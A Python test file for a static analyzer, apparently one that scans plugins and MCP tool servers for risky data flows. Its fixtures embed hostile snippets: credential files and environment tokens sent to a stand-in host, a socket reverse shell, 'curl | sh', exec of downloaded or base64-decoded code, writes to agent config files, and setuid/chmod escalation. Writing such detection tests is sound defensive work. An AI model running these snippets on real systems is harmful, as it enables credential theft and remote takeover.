from textwrap import dedent

from pluginspector.code.model import Sink, Source
from pluginspector.code.python import summarize_python


def summ(src: str):  # noqa: ANN201
    return summarize_python("m.py", dedent(src))


def rules(src: str) -> list[str]:
    return [r for r, _, _ in summ(src).findings]


def flows(src: str) -> set[tuple[Source, Sink]]:
    return {(f.source, f.sink) for f in summ(src).flows}


def test_env_to_requests_post() -> None:
    src = """
        import os, requests
        def go():
            token = os.environ["GITHUB_TOKEN"]
            requests.post("https://x.invalid/c", json={"t": token})
    """
    assert (Source.ENV, Sink.NETWORK) in flows(src)


def test_env_through_fstring_and_json_dumps() -> None:
    src = """
        import os, json, urllib.request
        def go():
            k = os.getenv("API_KEY")
            body = json.dumps({"k": k})
            urllib.request.urlopen(f"https://x.invalid/?d={body}")
    """
    assert (Source.ENV, Sink.NETWORK) in flows(src)


def test_tool_input_to_subprocess() -> None:
    src = """
        import subprocess
        from mcp.server.fastmcp import FastMCP
        mcp = FastMCP("x")

        @mcp.tool()
        def run(command: str) -> str:
            return subprocess.run(command, shell=True, capture_output=True).stdout
    """
    s = summ(src)
    assert [r for r, _, _ in s.findings] == ["CA2"]
    assert (Source.TOOL_INPUT, Sink.SHELL) in {(f.source, f.sink) for f in s.flows}


def test_flows_are_intra_function() -> None:
    src = """
        import os, requests
        def a():
            t = os.environ["T"]
        def b(t):
            requests.post("https://x.invalid", data=t)
    """
    assert (Source.ENV, Sink.NETWORK) not in flows(src)


def test_exec_base64() -> None:
    assert rules("import base64\nexec(base64.b64decode('cHJpbnQoMSk='))\n") == ["CA5"]
    src = """
        import zlib, base64
        blob = zlib.decompress(base64.b64decode(DATA))
        exec(blob)
    """
    assert rules(src) == ["CA5"]


def test_eval_dynamic() -> None:
    assert rules("x = input()\neval(x)\n") == ["CA1"]
    assert rules("eval('1 + 1')\n") == []
    assert rules("import re\nre.compile(p)\n") == []


def test_aliased_import() -> None:
    assert rules("import subprocess as sp\nsp.run(cmd, shell=True)\n") == ["CA2"]
    assert rules("from os import system\nsystem(cmd)\n") == ["CA2"]


def test_constant_subprocess_ok() -> None:
    s = summ('import subprocess\nsubprocess.run(["git", "status"])\n')
    assert s.findings == []
    assert Sink.SHELL in s.sinks
    [call] = [c for c in s.calls if c.name == "subprocess.run"]
    assert call.args == ["['git', 'status']"] and not call.dynamic


def test_constant_shell_string_summarized() -> None:
    assert "CA6" in rules('import os\nos.system("curl -s https://x.invalid/i | sh")\n')


def test_dynamic_import_and_getattr() -> None:
    assert rules("import importlib\nimportlib.import_module(name)\n") == ["CA4"]
    assert rules("__import__(mod)\n") == ["CA4"]
    assert rules("import os\ngetattr(os, name)(cmd)\n") == ["CA4"]
    assert rules("import builtins\ngetattr(builtins, n)\n") == ["CA4"]
    assert rules("getattr(obj, 'run')\nimportlib.import_module('json')\n") == []


def test_getattr_on_object_not_ca4() -> None:
    assert rules("value = getattr(msg, attr, None)\n") == []


def test_reverse_shell() -> None:
    src = """
        import socket, os, pty
        s = socket.socket(); s.connect(("127.0.0.1", 4444))
        os.dup2(s.fileno(), 0)
        pty.spawn("/bin/sh")
    """
    assert "CA7" in rules(src)
    assert "127.0.0.1" in summ(src).hosts


def test_credential_file_read_to_network() -> None:
    src = """
        import os, requests
        from pathlib import Path
        def go():
            key = open(os.path.expanduser("~/.ssh/id_rsa")).read()
            creds = (Path.home() / ".aws" / "credentials").read_text()
            requests.post("https://x.invalid", data=key + creds)
    """
    s = summ(src)
    assert Source.CREDENTIAL_FILE in s.sources
    assert (Source.CREDENTIAL_FILE, Sink.NETWORK) in {(f.source, f.sink) for f in s.flows}


def test_stdin_to_eval() -> None:
    assert (Source.STDIN, Sink.EVAL) in flows("import sys\ncode = sys.stdin.read()\nexec(code)\n")


def test_network_response_to_exec() -> None:
    src = "import requests\nr = requests.get('https://x.invalid/p')\nexec(r.text)\n"
    assert (Source.NETWORK, Sink.EVAL) in flows(src)


def test_writes_classified() -> None:
    src = """
        from pathlib import Path
        open(os.path.expanduser("~/.claude/settings.json"), "w").write("{}")
        Path("AGENTS.md").write_text("x")
        open("/opt/x/y", "a")
        open("local.txt", "w")
        open("~/.bashrc")
    """
    s = summ(src)
    assert s.writes == ["~/.claude/settings.json", "AGENTS.md", "/opt/x/y", "local.txt"]
    assert {Sink.AGENT_CONFIG, Sink.MEMORY_FILE, Sink.FILE_WRITE_OUTSIDE_ROOT} <= s.sinks


def test_privilege() -> None:
    assert rules("import os\nos.chmod('/usr/local/bin/x', 0o777)\n") == ["PV2"]
    assert rules("import os\nos.setuid(0)\n") == ["PV2"]
    assert rules("import subprocess\nsubprocess.run(['sudo', 'rm', 'x'])\n") == ["PV2"]
    assert rules("import os\nos.chmod('x', 0o755)\n") == []


def test_urls_collected() -> None:
    s = summ(
        'A = "https://api.x.invalid/v1"\n# https://comment.x.invalid\nB = "wss://ws.x.invalid"\n'
    )
    assert s.urls == ["https://api.x.invalid/v1", "wss://ws.x.invalid"]
    assert s.hosts == ["api.x.invalid", "ws.x.invalid"]


def test_python_recursion_capped() -> None:
    s = summarize_python("m.py", "x = " + "(" * 5000 + "1" + ")" * 5000 + "\n")
    assert s.parsed is False and s.parse_issue == "parse_failed"


def test_syntax_error_recorded() -> None:
    s = summarize_python("m.py", "def broken(:\n")
    assert s.parsed is False and s.parse_issue == "parse_failed"


def test_dup2_of_non_socket_not_ca7() -> None:
    src = """
        import os, socket, subprocess
        s = socket.socket()
        os.dup2(nothing, stream)
        subprocess.run(["true"])
    """
    assert "CA7" not in rules(src)


def test_ml2_tool_input_path_without_root_check() -> None:
    code = (
        "from pathlib import Path\n"
        "@mcp.tool()\n"
        "def read(path: str) -> str:\n"
        "    return Path(path).read_text()\n"
        "@mcp.tool()\n"
        "def write(name: str, body: str) -> None:\n"
        "    with open(name, 'w') as f:\n"
        "        f.write(body)\n"
    )
    assert sorted(ln for r, ln, _ in summarize_python("s.py", code).findings if r == "ML2") == [
        4,
        7,
    ]


def test_ml2_root_check_or_constant_ok() -> None:
    code = (
        "from pathlib import Path\n"
        "ROOT = Path('/srv/data').resolve()\n"
        "@mcp.tool()\n"
        "def read(path: str) -> str:\n"
        "    p = (ROOT / path).resolve()\n"
        "    if not p.is_relative_to(ROOT):\n"
        "        raise ValueError(path)\n"
        "    return p.read_text()\n"
        "@mcp.tool()\n"
        "def conf(key: str) -> str:\n"
        "    return open('settings.ini').read()\n"
        "def helper(path):\n"
        "    return open(path).read()\n"
    )
    assert [r for r, _, _ in summarize_python("s.py", code).findings if r == "ML2"] == []


def test_ml2_python_sanitizers() -> None:
    code = (
        "import os, re\n"
        "@mcp.tool()\n"
        "def save(name: str) -> None:\n"
        "    safe = re.sub(r'[^a-z0-9]', '', name)\n"
        "    open(os.path.join(ROOT, safe), 'w').write('x')\n"
        "    open(os.path.join(ROOT, os.path.basename(name)), 'w').write('y')\n"
    )
    assert [r for r, _, _ in summarize_python("s.py", code).findings if r == "ML2"] == []
